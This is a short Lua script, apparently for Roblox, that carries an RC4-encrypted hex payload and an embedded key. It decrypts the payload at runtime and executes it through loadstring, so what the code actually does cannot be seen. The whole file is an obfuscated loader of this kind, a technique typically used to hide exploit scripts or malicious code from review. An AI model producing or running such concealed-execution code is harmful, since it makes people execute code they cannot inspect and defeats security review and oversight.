--[[ ⚓ El Capitan on top ]]
local k="640410c70c2067e8259bb1208860e792a0e47d946f5ff86c2e46068e432fb055"
local d="6abdf710728ef413a3ccf90ecd5374f533c598ac2b49a0e2f4d968f2ecd55314c8c27adb2f296b7b8196832e71c22fc5d12fd10e2136aa18e9e4182b7fea59fa9b4a5cf10f278d516d4ea90fba301f534163e502c867ac3c74ea7bbc3406d8f612fa599c75ff87bacfb01e6fe51c991a82054aa3b0d7efb1f7b0bc808dc85b64bd2a267de0c62d3fa7a626e4cad8a5f8f3a8b3b27859b9f81a9579c4114a5820ee8d4aef8b94b31ba877c77919ab3c3deafef78b2c78e0becf545e85c1746a6aff3a9652d0049ae2173ae5923939417966c4248c5d3eb69fb574874c4103ca7d213698f0bda8fc9a35c704aa8d6eded8b4634110b1de74ff00957718c55f9f1d106a57d78795aaff71f698bfe5b6259e9bdf62f8e76ec0caa8f4c5b40b596d94d411f128a2f8d9cead8186d644cd736dc544ecf7fb12e3e49fa4d8007b8356fcd67026873ed5b49c5f450d9d6c3c868947b14a2c43a72fa2b6ffbf0fef2d241f6533b098bf4af77b3b7e985fb635b9d5fdbececa8f4aafa58d0a44b0b409ea5ff350509784b2abb2bf3089cb2883c2bf99e935f64a59b3fb64a486caf0132d04872b0b7e14086460e5a448f7ebd135f8"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
